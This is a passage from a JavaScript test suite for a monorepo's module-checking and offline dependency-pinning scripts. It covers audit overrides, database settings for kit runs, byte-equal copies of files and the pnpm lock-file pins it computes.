  // Each call is recorded, so a test can say which commands the check ran and on which folder.
  put(root, 'bin/listen-fire', '#!/bin/sh\necho "$@" >> "$(dirname "$0")/../listen-fire-calls.txt"\nexit 0\n');
  fs.chmodSync(path.join(root, 'bin/corepack'), 0o755);
  fs.chmodSync(path.join(root, 'bin/listen-fire'), 0o755);
  put(root, 'modules/foo/package.json', JSON.stringify({ name: '@listen-fire/foo', version: '1.0.0', publishTo: 'ghcr.io/x/foo', lf: { name: '@lf/foo', component: 'dist/foo.wasm' }, ...manifest }));
  put(root, 'modules/foo/dist/foo.wasm', 'wasm');
  return root;
};
const checkModule = (root, env = {}) => spawnSync(path.join(root, 'scripts/check-module.sh'), ['modules/foo'], { cwd: root, encoding: 'utf8', env: { ...process.env, LF_OFFLINE_PROOF: '', PATH: `${path.join(root, 'bin')}:${process.env.PATH}`, LF_PROGRAMS: path.join(root, 'bin/listen-fire'), ...env } });
const SCRIPTS = { 'code:type-check': 'tsc', test: 'jest' };

test('read-module: "private" that is not true or false (the text "true", say) is refused by name, not read as not private', () => {
  const text = rootWithModule('foo', { name: '@listen-fire/foo', private: 'true', lf: { name: '@lf/foo', component: 'dist/foo.wasm' } });
  for (const field of ['private', 'npm-package']) {
    const refused = readModule(text, 'foo', field);
    assert.equal(refused.status, 1, field);
    assert.match(refused.stderr, /Expected modules\/foo\/package\.json to give private as true or false; found "true"/);
  }
});

test('installed: a peer dependency the module does not have installed is named as not checked, not passed over', () => {
  const root = fs.realpathSync(scratch());
  const manifests = manifestsOf({ peerDependencies: { '@listen-fire/engine': '>=0.18.0' } });
  assert.deepEqual(checkInstalled({ modulesFolder: root, manifests, packed: [], semver }), ['modules/foo/package.json peerDependencies @listen-fire/engine ">=0.18.0": not installed under the module, so not checked']);
});

test('check-module: a NOTICE the writer cannot make is said so, not reported as one that differs', () => {
  const script = fs.readFileSync(path.join(here, 'check-module.sh'), 'utf8');
  assert.match(script, /to make NOTICE; it failed/);
});

test('check-module: after the install it checks the install against audit-overrides.json, and stops by name when that check fails or the file is missing', () => {
  const root = checkModuleRoot({ scripts: SCRIPTS, private: true, lf: { name: '@lf/foo', role: 'files', component: 'dist/foo.wasm' } });
  const ran = checkModule(root);
  assert.equal(ran.status, 0, ran.stdout + ran.stderr);
  assert.ok(ran.stdout.indexOf('== foo: install') < ran.stdout.indexOf('== foo: audit overrides') && ran.stdout.indexOf('== foo: audit overrides') < ran.stdout.indexOf('== foo: NOTICE'), 'after the install, before anything is built or tested');
  assert.equal(fs.readFileSync(path.join(root, 'audit-ran.txt'), 'utf8'), `check --overrides ${root}/audit-overrides.json --lock ${root}/pnpm-lock.yaml --root ${root}\n`);
  const failing = spawnSync(path.join(root, 'scripts/check-module.sh'), ['modules/foo'], { cwd: root, encoding: 'utf8', env: { ...process.env, AUDIT_EXIT: '1', PATH: `${path.join(root, 'bin')}:${process.env.PATH}`, LF_PROGRAMS: path.join(root, 'bin/listen-fire') } });
  assert.equal(failing.status, 1, failing.stdout + failing.stderr);
  assert.ok(!/== foo: type-check|== foo: unit tests/.test(failing.stdout), 'nothing else runs after a failed audit check');
  fs.rmSync(path.join(root, 'audit-overrides.json'));
  const missing = checkModule(root);
  assert.equal(missing.status, 1, missing.stdout + missing.stderr);
  assert.match(missing.stderr, /Expected audit-overrides\.json in .*, the engine's audit overrides with the commit they were taken from; found none/);
});

test('check-module: an adapter with no test script or no type check script fails by name', () => {
  for (const [missing, said] of [['test', /to have a test script, as an adapter does/], ['code:type-check', /to have a code:type-check script, as an adapter does/]]) {
    const { [missing]: _left, ...scripts } = SCRIPTS;
    const result = checkModule(checkModuleRoot({ scripts }));
    assert.equal(result.status, 1, result.stdout + result.stderr);
    assert.match(result.stderr, said);
  }
});

test('check-module: a module that fills a role runs the kit (modules test) on its own folder, as an adapter does, and says nothing of skipping it', () => {
  const root = checkModuleRoot({ private: true, lf: { name: '@lf/foo', role: 'files', component: 'dist/foo.wasm' } });
  const result = checkModule(root);
  assert.equal(result.status, 0, result.stdout + result.stderr);
  assert.ok(fs.readFileSync(path.join(root, 'listen-fire-calls.txt'), 'utf8').split('\n').includes('modules test modules/foo'), 'modules test was called with the module\'s folder');
  assert.match(result.stdout, /== foo: modules test, with listen-fire /);
  assert.doesNotMatch(result.stdout + result.stderr, /does not take a module/);
});

test('check-module: what a role module skips is kept, one line each, in .checked/<name>.skipped', () => {
  const root = checkModuleRoot({ private: true, lf: { name: '@lf/foo', role: 'files', component: 'dist/foo.wasm' } });
  const result = checkModule(root);
  assert.equal(result.status, 0, result.stdout + result.stderr);
  assert.deepEqual(fs.readFileSync(path.join(root, '.checked/foo.skipped'), 'utf8').split('\n').filter(Boolean), [
    'type-check (no code:type-check script; it fills the files role)',
    'unit tests (no test script; it fills the files role)',
  ]);
});

// A listen-fire that runs the kit as it does for a limiter: without --setting it judges what needs no database, writes the report and ends with exit 2.
const LIMITER_KIT = `#!/bin/sh
echo "$@" >> "$(dirname "$0")/../listen-fire-calls.txt"
if [ "$1 $2 $3 $4" = "modules test modules/foo " ]; then
  printf '%s' "$KIT_REPORT" > "$(dirname "$0")/../modules/foo/kit-report.json"
  exit 2
fi
exit 0
`;
const NO_DATABASE = JSON.stringify({ coverage: { role: 'limiter', notJudgedBecause: 'no database (a sentence the check does not read)', databaseSetting: 'url' } });
const limiterCheckRoot = () => {
  const root = checkModuleRoot({ private: true, lf: { name: '@lf/foo', role: 'limiter', component: 'dist/foo.wasm' } });
  put(root, 'bin/listen-fire', LIMITER_KIT);
  fs.chmodSync(path.join(root, 'bin/listen-fire'), 0o755);
  return root;
};
const kitCalls = (root) => fs.readFileSync(path.join(root, 'listen-fire-calls.txt'), 'utf8').split('\n').filter((line) => line.startsWith('modules test'));

test('check-module: a module whose kit run needs a database fails at modules test without LF_KIT_DATABASE_URL, naming the variable, the setting and how to give one; it is not skipped', () => {
  const root = limiterCheckRoot();
  const result = checkModule(root, { KIT_REPORT: NO_DATABASE, LF_KIT_DATABASE_URL: '' });
  assert.equal(result.status, 1, result.stdout + result.stderr);
  assert.match(result.stderr, /Expected LF_KIT_DATABASE_URL to give the database the kit run of modules\/foo needs \(its setting url\); found it unset\. Start a throwaway Postgres and give its address, such as LF_KIT_DATABASE_URL='postgres:\/\/user:password@127\.0\.0\.1:5432\/lf_kit\?sslmode=disable'/);
  assert.deepEqual(kitCalls(root), ['modules test modules/foo']);
  assert.ok(!fs.existsSync(path.join(root, '.checked/foo.sha256')), 'nothing is recorded as checked');
});

test('check-module: with LF_KIT_DATABASE_URL, the kit run is given the address as the setting the kit names, and the check passes', () => {
  const root = limiterCheckRoot();
  const address = 'postgres://kit:not-a-real-one@127.0.0.1:1/kit?sslmode=disable';
  const result = checkModule(root, { KIT_REPORT: NO_DATABASE, LF_KIT_DATABASE_URL: address });
  assert.equal(result.status, 0, result.stdout + result.stderr);
  assert.deepEqual(kitCalls(root), ['modules test modules/foo', `modules test modules/foo --setting url=${address}`]);
  assert.match(result.stdout, /== foo: modules test, with listen-fire 0\.18\.0, the database given as its setting url \(LF_KIT_DATABASE_URL\)/);
  assert.doesNotMatch(result.stdout + result.stderr, /not-a-real-one/, 'the check never prints the address');
});

test('check-module: an exit 2 that names no database setting is the kit\'s own error, and the check fails with it', () => {
  for (const report of [JSON.stringify({ coverage: { notJudgedBecause: null } }), 'not json']) {
    const root = limiterCheckRoot();
    const result = checkModule(root, { KIT_REPORT: report, LF_KIT_DATABASE_URL: 'postgres://a@127.0.0.1:1/b?sslmode=disable' });
    assert.equal(result.status, 2, result.stdout + result.stderr);
    assert.match(result.stderr, /Expected listen-fire 0\.18\.0 modules test to judge modules\/foo; it ended with exit 2, the kit's own error \(above\)\./);
    assert.deepEqual(kitCalls(root), ['modules test modules/foo']);
  }
});

test('check-module: the setting is the report\'s databaseSetting field alone; the sentence about it is not read', () => {
  const root = limiterCheckRoot();
  const result = checkModule(root, { KIT_REPORT: JSON.stringify({ coverage: { notJudgedBecause: 'no database (give one with --setting url=postgres://…?sslmode=disable)' } }), LF_KIT_DATABASE_URL: 'postgres://a@127.0.0.1:1/b?sslmode=disable' });
  assert.equal(result.status, 2, result.stdout + result.stderr);
  assert.match(result.stderr, /Expected listen-fire 0\.18\.0 modules test to judge modules\/foo; it ended with exit 2, the kit's own error \(above\)\./);
  assert.deepEqual(kitCalls(root), ['modules test modules/foo']);
});

test('check-module: a databaseSetting that is not a plain name (spaces, empty, a number, an =, a line break) is treated as absent', () => {
  for (const databaseSetting of ['a b', '', 7, 'url=x', 'url\nother', null, ['url']]) {
    const root = limiterCheckRoot();
    const result = checkModule(root, { KIT_REPORT: JSON.stringify({ coverage: { databaseSetting } }), LF_KIT_DATABASE_URL: 'postgres://a@127.0.0.1:1/b?sslmode=disable' });
    assert.equal(result.status, 2, `${JSON.stringify(databaseSetting)}: ${result.stdout}${result.stderr}`);
    assert.deepEqual(kitCalls(root), ['modules test modules/foo'], JSON.stringify(databaseSetting));
  }
});

test('check-module: a Rust module (a Cargo.toml) runs its test script as it is, with no jest flag; a TypeScript one is given --maxWorkers=2', () => {
  for (const [rust, said] of [[true, 'test'], [false, 'test -- --maxWorkers=2']]) {
    const root = checkModuleRoot({ private: true, scripts: { test: rust ? 'cargo test --locked --lib' : 'jest' }, lf: { name: '@lf/foo', role: 'limiter', component: 'dist/foo.wasm' } });
    if (rust) put(root, 'modules/foo/Cargo.toml', '[package]\nname = "foo"\n');
    put(root, 'bin/corepack', `#!/bin/sh\necho "$*" >> "${root}/corepack-calls.txt"\nexit 0\n`);
    const result = checkModule(root);
    assert.equal(result.status, 0, result.stdout + result.stderr);
    const calls = fs.readFileSync(path.join(root, 'corepack-calls.txt'), 'utf8').split('\n');
    assert.ok(calls.includes(`pnpm ${said}`), calls.join('\n'));
    assert.ok(calls.includes('pnpm build:component'), 'the component is built by its script');
  }
});

// ---- copies of this repository's files that a module carries -----------------------------------

// A module that must build and test in a repository of its own carries copies of what it reads from this one. Each copy is held
// equal to its original here, file for file and byte for byte, and is a plain file, never a link (a link would point nowhere there).
const repositoryRoot = path.resolve(here, '../..');
const COPIES = [
  { copy: 'role-modules/limiter-postgres/wit', original: 'packages/module-kit/wit' },
  { copy: 'role-modules/limiter-postgres/testdata/limiter-acquire-request.json', original: 'packages/engine-contracts/conformance/limiter-acquire-request.json' },
  { copy: 'role-modules/limiter-postgres/testdata/limiter-buckets.json', original: 'packages/engine-contracts/conformance/limiter-buckets.json' },
  { copy: 'role-modules/limiter-postgres/testdata/postgres_sslmode_cases.json', original: 'crates/lf/testdata/postgres_sslmode_cases.json' },
];
// Every file under `at` (or `at` itself), relative to it, each checked to be a plain file.
const plainFilesOf = (at) => {
  const stat = fs.lstatSync(at);
  if (stat.isFile()) return [''];
  assert.ok(stat.isDirectory(), `${path.relative(repositoryRoot, at)} is a plain file or a folder, not a link`);
  return fs.readdirSync(at, { recursive: true }).filter((each) => !fs.lstatSync(path.join(at, each)).isDirectory()).map((each) => {
    assert.ok(fs.lstatSync(path.join(at, each)).isFile(), `${path.relative(repositoryRoot, path.join(at, each))} is a plain file, not a link`);
    return each;
  }).sort();
};

for (const { copy, original } of COPIES) {
  test(`the copy ${copy} equals its original ${original}`, () => {
    const copied = plainFilesOf(path.join(repositoryRoot, copy));
    assert.deepEqual(copied, plainFilesOf(path.join(repositoryRoot, original)), `${copy} holds the same files as ${original}: copy the original again`);
    for (const file of copied) {
      const at = (root) => path.join(repositoryRoot, root, file);
      assert.ok(fs.readFileSync(at(copy)).equals(fs.readFileSync(at(original))), `${path.join(copy, file)} differs from ${path.join(original, file)}: copy the original again (the copy is never edited by hand)`);
    }
  });
}

test('the Rust limiter pins the toolchain the repository builds with: its rust-toolchain.toml channel equals the repository\'s', () => {
  const channelOf = (file) => {
    const found = fs.readFileSync(path.join(repositoryRoot, file), 'utf8').match(/^channel\s*=\s*"([^"]+)"/m);
    assert.ok(found, `${file} names a channel`);
    return found[1];
  };
  const own = channelOf('role-modules/limiter-postgres/rust-toolchain.toml');
  assert.match(own, /^\d+\.\d+\.\d+$/, 'an exact version, never stable');
  assert.equal(own, channelOf('rust-toolchain.toml'), 'role-modules/limiter-postgres/rust-toolchain.toml names a channel other than the repository\'s rust-toolchain.toml: write the same one');
  assert.match(fs.readFileSync(path.join(repositoryRoot, 'role-modules/limiter-postgres/rust-toolchain.toml'), 'utf8'), /^targets = \["wasm32-wasip2"\]$/m);
});

// ---- the offline pins stay inside what the modules declare ------------------

const semver = loadSemver(path.resolve(here, '../..'));
const manifestsOf = (declared) => [{ folder: 'foo', manifest: { name: '@listen-fire/foo', ...declared } }];
const LOCK = `lockfileVersion: '9.0'

packages:

  tldts-core@6.1.44:
    resolution: {integrity: sha512-x}

  tldts-core@7.0.1:
    resolution: {integrity: sha512-y}

snapshots:

  tldts-core@6.1.44: {}

  tldts-core@7.0.1: {}
`;
const pinFor = (missing, declared, options = {}) => decide({ missing, manifests: manifestsOf(declared), lock: readLock(options.lock ?? LOCK), parentDependencies: () => undefined, semver, existing: options.existing ?? [] });
const pinRefusal = (fn, pattern) => assert.throws(fn, (error) => error instanceof PinRefusal && pattern.test(error.message), `expected a refusal matching ${pattern}`);

test('pins: a missing direct dependency is pinned to the lock file version inside the declared range', () => {
  const pin = pinFor({ name: 'tldts-core', version: '7.4.0' }, { dependencies: { 'tldts-core': '^7.0.0' } });
  assert.deepEqual([pin.kind, pin.version, pin.range, overrideKeys(pin)], ['direct', '7.0.1', '^7.0.0', ['@listen-fire/foo>tldts-core']]);
});

test('pins: a direct pin is scoped to the module that declares the package, one key for each declaring module, never a global override', () => {
  const manifests = [
    { folder: 'a', manifest: { name: '@listen-fire/a', dependencies: { 'tldts-core': '^7.0.0' } } },
    { folder: 'b', manifest: { name: '@listen-fire/b', devDependencies: { 'tldts-core': '>=7' } } },
    { folder: 'c', manifest: { name: '@listen-fire/c', dependencies: { other: '1' } } },
  ];
  const pin = decide({ missing: { name: 'tldts-core', version: '7.4.0' }, manifests, lock: readLock(LOCK), parentDependencies: () => undefined, semver, existing: [] });
  assert.deepEqual(overrideKeys(pin), ['@listen-fire/a>tldts-core', '@listen-fire/b>tldts-core']);
  assert.ok(overrideKeys(pin).every((key) => key.includes('>')));
});

test('pins: a prerelease satisfies a range only when the range names a prerelease of the same version', () => {
  const lock = "lockfileVersion: '9.0'\n\npackages:\n\n  tldts-core@1.2.3-beta.1:\n    resolution: {integrity: x}\n\nsnapshots:\n\n  tldts-core@1.2.3-beta.1: {}\n";
  const pinned = (range) => pinFor({ name: 'tldts-core', version: '9.9.9' }, { dependencies: { 'tldts-core': range } }, { lock });
  pinRefusal(() => pinned('^1.2.0'), /"\^1\.2\.0"/);
  assert.equal(pinned('^1.2.3-beta.0').version, '1.2.3-beta.1');
  const manifests = manifestsOf({ dependencies: { 'tldts-core': '^1.2.0' } });
  pinRefusal(() => checkPacked({ manifests, packed: [{ name: 'tldts-core', version: '1.2.3-beta.1' }], semver, engine: '/checkout' }), /to satisfy the range/);
  assert.equal(checkPacked({ manifests: manifestsOf({ dependencies: { 'tldts-core': '^1.2.3-beta.0' } }), packed: [{ name: 'tldts-core', version: '1.2.3-beta.1' }], semver, engine: '/checkout' }).length, 1);
  const root = fs.realpathSync(scratch());
  put(root, 'foo/node_modules/tldts-core/package.json', JSON.stringify({ version: '1.2.3-beta.1' }));
  pinRefusal(() => checkInstalled({ modulesFolder: root, manifests, packed: [{ name: 'tldts-core', version: '1.2.3-beta.1' }], semver }), /resolved to 1\.2\.3-beta\.1/);
  assert.equal(semver.satisfies('1.2.3-beta.1', '^1.2.0'), false);
});

test('pins: a version outside the declared range is refused, naming the range and what the lock file holds', () => {
  pinRefusal(() => pinFor({ name: 'tldts-core', version: '10.1.0' }, { dependencies: { 'tldts-core': '^10.0.0' } }), /"\^10\.0\.0" \(modules\/foo\/package\.json\).*it holds 6\.1\.44, 7\.0\.1/);
});

test('pins: every module that declares the package must be satisfied, peer dependencies included', () => {
  const both = { dependencies: { 'tldts-core': '^7.0.0' }, peerDependencies: { 'tldts-core': '>=6 <7' } };
  pinRefusal(() => pinFor({ name: 'tldts-core', version: '7.4.0' }, both), /"\^7\.0\.0" \(modules\/foo\/package\.json\) and ">=6 <7"/);
});

test('pins: a range the proof cannot judge is refused by name, not passed', () => {
  pinRefusal(() => pinFor({ name: 'tldts-core', version: '7.4.0' }, { dependencies: { 'tldts-core': 'workspace:^' } }), /not.*published version range|as a published version range; found "workspace:\^"/);
});

test('pins: the same package missing after its pin is refused, not pinned again', () => {
  const existing = [{ kind: 'direct', name: 'tldts-core', version: '7.0.1', range: '^7.0.0' }];
  pinRefusal(() => pinFor({ name: 'tldts-core', version: '7.0.1' }, { dependencies: { 'tldts-core': '^7.0.0' } }, { existing }), /store to hold tldts-core 7\.0\.1, which the proof pinned it to/);
});

test('pins: pnpm\'s log names the missing package and the packages that asked for it', () => {
  const log = ' ERR_PNPM_NO_OFFLINE_TARBALL  A package is missing from the store but cannot download it in offline mode. The missing package may be downloaded from https://registry.npmjs.org/qs/-/qs-6.17.2.tgz.\n\nThis error happened while installing the dependencies of @modelcontextprotocol/sdk@1.32.1\n at express@5.3.0\n';
  assert.deepEqual(parseMissing(log), [{ name: 'qs', version: '6.17.2', parent: { name: 'express', version: '5.3.0' } }]);
  const plain = ' ERR_PNPM_NO_OFFLINE_TARBALL  A package is missing ... https://registry.npmjs.org/@scope/pkg/-/pkg-1.2.3-beta.1.tgz.\n';
  assert.deepEqual(parseMissing(plain), [{ name: '@scope/pkg', version: '1.2.3-beta.1', parent: undefined }]);
  assert.deepEqual(parseMissing('Done\n'), []);
});

test('pins: pnpm\'s log of a package whose dependency has no cached metadata names the package it chose and the package that asked for it', () => {
  const log = ' ERR_PNPM_NO_OFFLINE_META  Failed to resolve rimraf@>=5.0.1 <6.0.0-0 in package mirror /cache/metadata/registry.npmjs.org/rimraf.json\n\nThis error happened while installing the dependencies of @google-cloud/documentai@9.4.0\n at google-gax@5.0.8\n';
  assert.deepEqual(parseMissing(log), [{ name: 'google-gax', version: '5.0.8', parent: { name: '@google-cloud/documentai', version: '9.4.0' }, because: 'its dependency rimraf@>=5.0.1 <6.0.0-0 has no metadata offline' }]);
});

test('held: a package whose dependency has no metadata offline is held to the version the lock gives its parent, inside the parent\'s range, and said so', () => {
  const lock = `lockfileVersion: '9.0'

packages:

  google-gax@5.0.3:
    resolution: {integrity: x}

snapshots:

  '@google-cloud/documentai@9.4.0':
    dependencies:
      google-gax: 5.0.3

  google-gax@5.0.3: {}
`;
  const missing = { name: 'google-gax', version: '5.0.8', parent: { name: '@google-cloud/documentai', version: '9.4.0' }, because: 'its dependency rimraf@>=5.0.1 <6.0.0-0 has no metadata offline' };
  const pin = decide({ missing, manifests: manifestsOf({ devDependencies: { '@google-cloud/documentai': '9.4.0' } }), lock: readLock(lock), parentDependencies: () => ({ 'google-gax': '^5.0.0' }), semver, existing: [] });
  assert.deepEqual([pin.kind, pin.version, overrideKeys(pin)], ['held', '5.0.3', ['@google-cloud/documentai@9.4.0>google-gax']]);
  assert.match(pinSaid(pin), /held: google-gax of @google-cloud\/documentai@9\.4\.0, which declares "\^5\.0\.0" for it, held to 5\.0\.3 .*pnpm wanted 5\.0\.8; its dependency rimraf@>=5\.0\.1 <6\.0\.0-0 has no metadata offline/);
  pinRefusal(() => decide({ missing, manifests: manifestsOf({}), lock: readLock(lock), parentDependencies: () => ({ 'google-gax': '^6.0.0' }), semver, existing: [] }), /in its declared range "\^6\.0\.0"; it gives 5\.0\.3/);
});

test('packed: an engine package that does not satisfy a module\'s declared range stops the proof, naming both', () => {
  const manifests = manifestsOf({ devDependencies: { '@listen-fire/engine': '^0.18.0' }, peerDependencies: { '@listen-fire/engine': '>=0.12.0 <1.0.0' } });
  const lines = checkPacked({ manifests, packed: [{ name: '@listen-fire/engine', version: '0.18.2' }, { name: '@listen-fire/handbook', version: '0.18.0' }], semver, engine: '/checkout' });
  assert.equal(lines.length, 3);
  assert.match(lines[0], /@listen-fire\/engine 0\.18\.2: packed from \/checkout; modules\/foo\/package\.json declares "\^0\.18\.0" in devDependencies/);
  pinRefusal(() => checkPacked({ manifests, packed: [{ name: '@listen-fire/engine', version: '0.17.0' }], semver, engine: '/checkout' }), /\/checkout's @listen-fire\/engine 0\.17\.0 to satisfy the range modules\/foo\/package\.json declares for it in devDependencies, "\^0\.18\.0"/);
});

test('installed: an engine package that resolved outside the declared range stops the proof', () => {
  const root = fs.realpathSync(scratch());
  put(root, 'foo/node_modules/@listen-fire/module-kit/package.json', JSON.stringify({ version: '0.16.0' }));
  const manifests = manifestsOf({ dependencies: { '@listen-fire/module-kit': '^0.17.0' } });
  pinRefusal(() => checkInstalled({ modulesFolder: root, manifests, packed: [], semver }), /install to give modules\/foo\/package\.json @listen-fire\/module-kit a version in "\^0\.17\.0" \(dependencies\); it resolved to 0\.16\.0/);
  put(root, 'foo/node_modules/@listen-fire/module-kit/package.json', JSON.stringify({ version: '0.17.0' }));
  assert.deepEqual(checkInstalled({ modulesFolder: root, manifests, packed: [{ name: '@listen-fire/module-kit', version: '0.17.0' }], semver }), ['modules/foo/package.json dependencies @listen-fire/module-kit "^0.17.0": installed 0.17.0, from the tarball packed from the engine checkout']);
});

test('pin command: exits 3 when the log names nothing, 0 when it pinned, 1 when it refused', () => {
  const root = fs.realpathSync(scratch());
  put(root, 'modules/foo/package.json', JSON.stringify({ name: '@listen-fire/foo', dependencies: { 'tldts-core': '^7.0.0' } }));
  put(root, 'repo/package.json', JSON.stringify({ pnpm: { overrides: {} } }));
  put(root, 'lock.yaml', LOCK);
  const run = () => spawnSync(process.execPath, [path.join(here, 'offline-pins.mjs'), 'pin', '--log', path.join(root, 'install.log'), '--lock', path.join(root, 'lock.yaml'), '--package', path.join(root, 'repo/package.json'), '--modules', path.join(root, 'modules'), '--engine', path.resolve(here, '../..'), '--pins', path.join(root, 'pins.json')], { encoding: 'utf8' });
  put(root, 'install.log', 'Done\n');
  assert.equal(run().status, 3);
  put(root, 'install.log', ' ERR_PNPM_NO_OFFLINE_TARBALL  ... https://registry.npmjs.org/tldts-core/-/tldts-core-7.4.0.tgz.\n');
  const pinned = run();
  assert.equal(pinned.status, 0, pinned.stderr);
  assert.match(pinned.stdout, /pinned: tldts-core declared "\^7\.0\.0", pinned to 7\.0\.1/);
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(root, 'repo/package.json'), 'utf8')).pnpm.overrides, { '@listen-fire/foo>tldts-core': '7.0.1' });
  const again = run();
  assert.equal(again.status, 1);
  assert.match(again.stderr, /pinned it to/);
});

// ---- the main repository's audit overrides travel with the module ------------

const AUDIT_OVERRIDES = {
  'parser@>=4.0.0 <4.5.5': '^4.5.5',
  '@scope/deep@<2.0.1': '^2.0.1',
  'real@<1.0.1': '^1.0.1',
  'kitdep@<1.0.1': '^1.0.1',
  'kitdev@<2': '^2',
  'leaf@<3': '^3',
  'unrelated@<1': '^1',
};
const AUDIT_LOCK = `lockfileVersion: '9.0'

importers:

  modules/foo:
    dependencies:
      '@listen-fire/module-kit':
        specifier: workspace:^
        version: link:../../packages/module-kit
      aws:
        specifier: 1.0.0
        version: 1.0.0(peer@1.0.0)
      zod:
        specifier: 4.6.7
        version: 4.6.7
    devDependencies:
      cjs:
        specifier: npm:real@1.0.0
        version: real@1.0.0

  packages/module-kit:
    dependencies:
      kitdep:
        specifier: 1.0.0
        version: 1.0.0
    devDependencies:
      kitdev:
        specifier: 1.0.0
        version: 1.0.0

packages:

  aws@1.0.0:
    resolution: {integrity: x}

snapshots:

  aws@1.0.0(peer@1.0.0):
    dependencies:
      parser: 4.5.7
      '@scope/deep': 2.0.0

  parser@4.5.7: {}

  '@scope/deep@2.0.0':
    optionalDependencies:
      leaf: 3.0.0

  leaf@3.0.0: {}

  kitdep@1.0.0: {}

  kitdev@1.0.0: {}

  real@1.0.0: {}

  zod@4.6.7: {}

  unrelated@0.5.0: {}
`;

function withAudit(fixture, { overrides = AUDIT_OVERRIDES, lock = AUDIT_LOCK } = {}) {
  put(fixture.main, 'package.json', JSON.stringify({ name: 'main', private: true, pnpm: { overrides } }));
  if (lock !== null) put(fixture.main, 'pnpm-lock.yaml', lock);
  git(fixture.main, 'add', 'package.json', ...(lock === null ? [] : ['pnpm-lock.yaml']));
  git(fixture.main, 'commit', '--quiet', '-m', 'audit overrides');
  return { ...fixture, audit: git(fixture.main, 'rev-parse', 'HEAD').trim() };
}

test('every script a written repository carries finds the scripts it imports beside it', () => {
  for (const file of scriptsBesideTheScript.filter((each) => each.endsWith('.mjs'))) {
    const text = fs.readFileSync(path.join(here, path.basename(file)), 'utf8');
    for (const [, imported] of text.matchAll(/from '\.\/([^']+)'/g)) assert.ok(scriptsBesideTheScript.includes(`scripts/${imported}`), `${file} imports ./${imported}, which a written repository does not get`);
  }
});

test('overrides: the closure is the module\'s own lists, then every dependency the lock gives, through a workspace link by its runtime lists only', () => {
  const { names: closure, edges } = closureOf(parseLock(AUDIT_LOCK), 'modules/foo');
  assert.equal(edges, 8);
  assert.deepEqual([...closure.keys()].sort(), ['@scope/deep', 'aws', 'kitdep', 'leaf', 'parser', 'real', 'zod']);
  assert.deepEqual([...closure.get('aws')], ['1.0.0']);
});

test('overrides: a name is read from every key form, and only an override naming a package in the closure is chosen, sorted by key', () => {
  assert.deepEqual(['fast-xml-parser@>=4.0.0 <4.5.5', '@grpc/grpc-js@>=1.0.0 <1.14.5', 'plain', 'a>b@<2', '@s/a>@s/b'].map(overriddenName), ['fast-xml-parser', '@grpc/grpc-js', 'plain', 'b', '@s/b']);
  const chosen = overridesInClosure({ overrides: AUDIT_OVERRIDES, closure: closureOf(parseLock(AUDIT_LOCK), 'modules/foo').names });
  assert.deepEqual(chosen.map((each) => each.key), ['@scope/deep@<2.0.1', 'kitdep@<1.0.1', 'leaf@<3', 'parser@>=4.0.0 <4.5.5', 'real@<1.0.1']);
  assert.deepEqual(chosen.find((each) => each.name === 'parser').versions, ['4.5.7']);
});

test('overrides: the move copies those that apply to the module into the written package.json, lists each, and gives the same file every run', () => {
  const fixture = withAudit(makeMainCheckout());
  const template = makeTemplate();
  const said = [];
  const one = path.join(scratch(), 'one');
  const two = path.join(scratch(), 'two');
  moveModule(options({ ...fixture, first: fixture.audit }, template, one), (line) => said.push(line));
  moveModule(options({ ...fixture, first: fixture.audit }, template, two), quiet);
  const written = JSON.parse(fs.readFileSync(path.join(one, 'package.json'), 'utf8'));
  assert.deepEqual(Object.entries(written.pnpm.overrides), [['@scope/deep@<2.0.1', '^2.0.1'], ['kitdep@<1.0.1', '^1.0.1'], ['leaf@<3', '^3'], ['parser@>=4.0.0 <4.5.5', '^4.5.5'], ['real@<1.0.1', '^1.0.1']]);
  assert.ok(fs.readFileSync(path.join(one, 'package.json')).equals(fs.readFileSync(path.join(two, 'package.json'))));
  assert.ok(said.some((line) => line.includes('"parser@>=4.0.0 <4.5.5": "^4.5.5" (applies to parser; the lock holds 4.5.7)')), said.join('\n'));
  assert.ok(!said.some((line) => line.includes('applies to unrelated')), 'an override for a package outside the closure is not copied');
  assert.ok(said.some((line) => line.includes('not copied: "unrelated@<1": "^1"')), said.join('\n'));
});

test('overrides: a main repository with no overrides copies none, and one with overrides but no lock file is refused by name', () => {
  const none = makeMainCheckout();
  const target = path.join(scratch(), 'out');
  moveModule(options(none, makeTemplate(), target), quiet);
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(target, 'package.json'), 'utf8')).pnpm, { onlyBuiltDependencies: [] });
  const fixture = withAudit(makeMainCheckout(), { lock: null });
  refusal(() => moveModule(options({ ...fixture, first: fixture.audit }, makeTemplate(), path.join(scratch(), 'out')), quiet), /holds pnpm overrides.*no pnpm-lock\.yaml at that commit/);
  const noImporter = withAudit(makeMainCheckout(), { lock: "lockfileVersion: '9.0'\n\nimporters:\n\n  modules/other: {}\n" });
  refusal(() => moveModule(options({ ...noImporter, first: noImporter.audit }, makeTemplate(), path.join(scratch(), 'out')), quiet), /no importer modules\/foo/);
});

test('pins: the install\'s bound follows the dependency lines of the modules\' closure in the lock, with a hard cap', async () => {
  const { triesBound, HARD_MAX_PINS } = await import('./offline-pins.mjs');
  const lock = parseLock(AUDIT_LOCK);
  // 8 dependency lines in modules/foo's closure, plus a pin's slack, plus the install that finishes.
  assert.equal(triesBound({ lock, folders: ['foo'] }), 8 + 25 + 1);
  assert.equal(triesBound({ lock, folders: ['unknown'] }), HARD_MAX_PINS + 1, 'a module the lock does not hold gets the hard cap');
  const wide = { importers: new Map([['modules/wide', { deps: Array.from({ length: 5000 }, (_, at) => ({ field: 'dependencies', name: `p${at}`, value: '1.0.0' })) }]]), snapshots: new Map() };
  assert.equal(triesBound({ lock: wide, folders: ['wide'] }), HARD_MAX_PINS + 1);
});

test('the bound command takes a lock file and a modules folder, and no engine checkout', () => {
  const root = fs.realpathSync(scratch());
  put(root, 'modules/foo/package.json', JSON.stringify({ name: '@listen-fire/foo' }));
  put(root, 'lock.yaml', AUDIT_LOCK);
  const run = spawnSync(process.execPath, [path.join(here, 'offline-pins.mjs'), 'bound', '--lock', path.join(root, 'lock.yaml'), '--modules', path.join(root, 'modules')], { encoding: 'utf8' });
  assert.equal(run.status, 0, run.stderr);
  assert.equal(run.stdout.trim(), String(8 + 25 + 1));
});

// offline-install.sh with the install and the pins faked: a corepack that always says one package is missing, and an offline-pins.mjs that
// answers `bound` with a number of tries and `pin` with an exit status.
function offlineInstall({ tries, pinExit }) {
  const root = fs.realpathSync(scratch());
  put(root, 'scripts/offline-install.sh', fs.readFileSync(path.join(here, 'offline-install.sh'), 'utf8'));
  fs.chmodSync(path.join(root, 'scripts/offline-install.sh'), 0o755);
